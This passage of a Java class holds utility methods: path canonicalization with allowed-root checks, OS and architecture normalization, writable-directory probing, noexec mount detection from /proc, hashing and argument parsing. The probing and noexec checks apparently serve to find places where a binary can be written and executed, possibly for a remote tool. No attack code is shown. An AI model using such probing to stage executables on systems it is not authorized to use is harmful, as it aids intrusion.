        if (NIO_FILE_TO_PATH != null && NIO_PATH_TO_REAL != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                Object real = NIO_PATH_TO_REAL.invoke(p, new Object[]{NIO_EMPTY_LINK_OPTS});
                if (real != null) return real.toString();
            } catch (Throwable ignored) {
                return null;
            }
        }
        if (!f.exists()) return null;
        try {
            return f.getCanonicalPath();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String joinAndCanonicalizeTail(String baseReal, List tail) {
        File reb = new File(baseReal);
        for (int i = 0; i < tail.size(); i++) {
            reb = new File(reb, (String) tail.get(i));
        }
        try {
            return reb.getCanonicalPath();
        } catch (Throwable t) {
            return null;
        }
    }

    private static String canonicalizePath(String rawPath) {
        if (rawPath == null) return null;
        String trimmed = rawPath.trim();
        if (trimmed.length() == 0 || trimmed.indexOf('\0') >= 0) return null;
        File f = new File(trimmed).getAbsoluteFile();
        String direct = tryRealOrCanonicalExisting(f);
        if (direct != null) return trimTrailingPathSep(direct);
        if (nioIsSymbolicLink(f)) return null;
        List tail = new ArrayList();
        File cur = f;
        while (true) {
            String name = cur.getName();
            File parent = cur.getParentFile();
            if (parent == null) {
                try {
                    return trimTrailingPathSep(f.getCanonicalPath());
                } catch (Throwable t) {
                    return null;
                }
            }
            if (name != null && name.length() > 0) {
                tail.add(0, name);
            }
            cur = parent;
            String ancReal = tryRealOrCanonicalExisting(cur);
            if (ancReal != null) {
                String joined = joinAndCanonicalizeTail(ancReal, tail);
                return joined != null ? trimTrailingPathSep(joined) : null;
            }
            if (nioIsSymbolicLink(cur)) {
                return null;
            }
        }
    }

    private static String trimTrailingPathSep(String p) {
        if (p == null || p.length() == 0) return p;
        while (p.length() > 1 && (p.endsWith("/") || p.endsWith("\\"))) {
            if (p.length() == 3 && Character.isLetter(p.charAt(0)) && p.charAt(1) == ':') {
                break;
            }
            if (p.length() == 2 && p.charAt(0) == '\\' && p.charAt(1) == '\\') {
                break;
            }
            p = p.substring(0, p.length() - 1);
        }
        return p;
    }

    private static boolean pathWithinRoot(String canonTarget, String canonRoot) {
        if (canonTarget == null || canonRoot == null || canonTarget.length() == 0 || canonRoot.length() == 0) {
            return false;
        }
        String t = trimTrailingPathSep(canonTarget);
        String r = trimTrailingPathSep(canonRoot);
        boolean isWin = (File.separatorChar == '\\');
        String cmpT = isWin ? t.toLowerCase(Locale.ENGLISH) : t;
        String cmpR = isWin ? r.toLowerCase(Locale.ENGLISH) : r;
        if (cmpT.equals(cmpR)) return true;
        String prefix = (cmpR.endsWith("/") || cmpR.endsWith("\\")) ? cmpR : (cmpR + File.separator);
        return cmpT.startsWith(prefix);
    }

    private static String canonicalizeWithinAllowedRoots(String rawPath, String allowedRootsRaw) {
        if (rawPath == null) return null;
        if (hasAllowedRoots(allowedRootsRaw) && !isExplicitAbsolutePath(rawPath)) {
            return null;
        }
        String canonTarget = canonicalizePath(rawPath);
        if (canonTarget == null) return null;
        if (!hasAllowedRoots(allowedRootsRaw)) return canonTarget;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canonRoot = canonicalizePath(line);
            if (canonRoot == null) continue;
            if (pathWithinRoot(canonTarget, canonRoot)) {
                return canonTarget;
            }
        }
        return null;
    }

    // ==================== Utilities ====================

    private static String normalizeOs(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if (s.indexOf("mac") >= 0 || s.indexOf("darwin") >= 0 || s.indexOf("os x") >= 0) return "darwin";
        if (s.indexOf("win") >= 0) return "windows";
        if (s.indexOf("linux") >= 0) return "linux";
        return s;
    }

    private static String normalizeArch(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if ("amd64".equals(s) || "x86_64".equals(s) || "x64".equals(s)) return "x86_64";
        if ("aarch64".equals(s) || "arm64".equals(s)) return "aarch64";
        if ("x86".equals(s) || "i386".equals(s) || "i486".equals(s) || "i586".equals(s) || "i686".equals(s)) return "x86";
        return s;
    }

    private static String detectBits(String osArch) {
        String model = System.getProperty("sun.arch.data.model", "").trim();
        if ("32".equals(model) || "64".equals(model)) return model;
        String lower = osArch == null ? "" : osArch.toLowerCase();
        if (lower.indexOf("64") >= 0) return "64";
        return "32";
    }

    private static boolean probeWritable(File dir) {
        if (dir == null || !dir.isDirectory()) return false;
        File p = null;
        try {
            p = File.createTempFile("noone-hlp-probe-", ".tmp", dir);
            FileOutputStream fos = new FileOutputStream(p);
            fos.write(1);
            fos.close();
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (p != null) p.delete();
        }
    }

    private static boolean isLinuxNoExec(File dir) {
        if (dir == null) return false;
        String os = System.getProperty("os.name", "").toLowerCase();
        if (os.indexOf("linux") < 0) return false;
        String target = canonicalizePath(dir.getPath());
        if (target == null) target = dir.getAbsolutePath();
        File f = new File("/proc/self/mountinfo");
        boolean mi = true;
        if (!f.isFile() || !f.canRead()) { f = new File("/proc/mounts"); mi = false; }
        if (!f.isFile() || !f.canRead()) return false;
        BufferedReader br = null;
        int bestLen = -1;
        boolean bestNoExec = false;
        try {
            br = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                String mp = null;
                String opts = null;
                if (mi) {
                    String[] parts = line.split(" ");
                    if (parts.length >= 6) {
                        mp = unescapeMountPath(parts[4]);
                        opts = parts[5];
                        int sep = line.indexOf(" - ");
                        if (sep > 0) {
                            String[] after = line.substring(sep + 3).split(" ");
                            if (after.length >= 3) opts = opts + "," + after[2];
                        }
                    }
                } else {
                    String[] parts = line.split(" ");
                    if (parts.length >= 4) {
                        mp = unescapeMountPath(parts[1]);
                        opts = parts[3];
                    }
                }
                if (mp == null || opts == null) continue;
                boolean match = "/".equals(mp) ? target.startsWith("/") : (target.equals(mp) || target.startsWith(mp + "/"));
                if (match && mp.length() > bestLen) {
                    bestLen = mp.length();
                    bestNoExec = hasNoExecOption(opts);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (br != null) { try { br.close(); } catch (Throwable ignored) {} }
        }
        return bestNoExec;
    }

    private static boolean hasNoExecOption(String opts) {
        if (opts == null) return false;
        String[] tokens = opts.split(",");
        for (int i = 0; i < tokens.length; i++) {
            if ("noexec".equals(tokens[i].trim())) return true;
        }
        return false;
    }

    private static String unescapeMountPath(String raw) {
        if (raw == null) return "";
        if (raw.indexOf('\\') < 0) return raw;
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\\' && i + 3 < raw.length()) {
                try {
                    sb.append((char) Integer.parseInt(raw.substring(i + 1, i + 4), 8));
                    i += 3;
                    continue;
                } catch (Throwable ignored) {}
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) deleteRecursive(kids[i]);
            }
        }
        if (!f.delete()) {
            try { f.deleteOnExit(); } catch (Throwable ignored) {}
        }
    }

    private static void writeBE16(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 8) & 0xFF);
        b[off + 1] = (byte) (v & 0xFF);
    }

    private static void writeBE32(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 24) & 0xFF);
        b[off + 1] = (byte) ((v >>> 16) & 0xFF);
        b[off + 2] = (byte) ((v >>> 8) & 0xFF);
        b[off + 3] = (byte) (v & 0xFF);
    }

    private static String sha256Hex(byte[] data) {
        try { return hexEncode(MessageDigest.getInstance("SHA-256").digest(data)); }
        catch (Exception e) { throw new RuntimeException(e); }
    }

    private static String randomHex(int n) {
        byte[] b = new byte[n];
        new SecureRandom().nextBytes(b);
        return hexEncode(b);
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String bytesToUtf8(byte[] b) {
        try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
    }

    private static int parseTimeoutMs(String raw) {
        int v = parseInt(raw, DEFAULT_TIMEOUT_MS);
        if (v < 100) v = DEFAULT_TIMEOUT_MS;
        if (v > MAX_TIMEOUT_MS) v = MAX_TIMEOUT_MS;
        return v;
    }

    private static boolean isTrue(String s) {
        return "1".equals(s) || "true".equalsIgnoreCase(s);
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static String argString(Map args, String key, String def) {
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) return bytesToUtf8((byte[]) v);
        return String.valueOf(v);
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
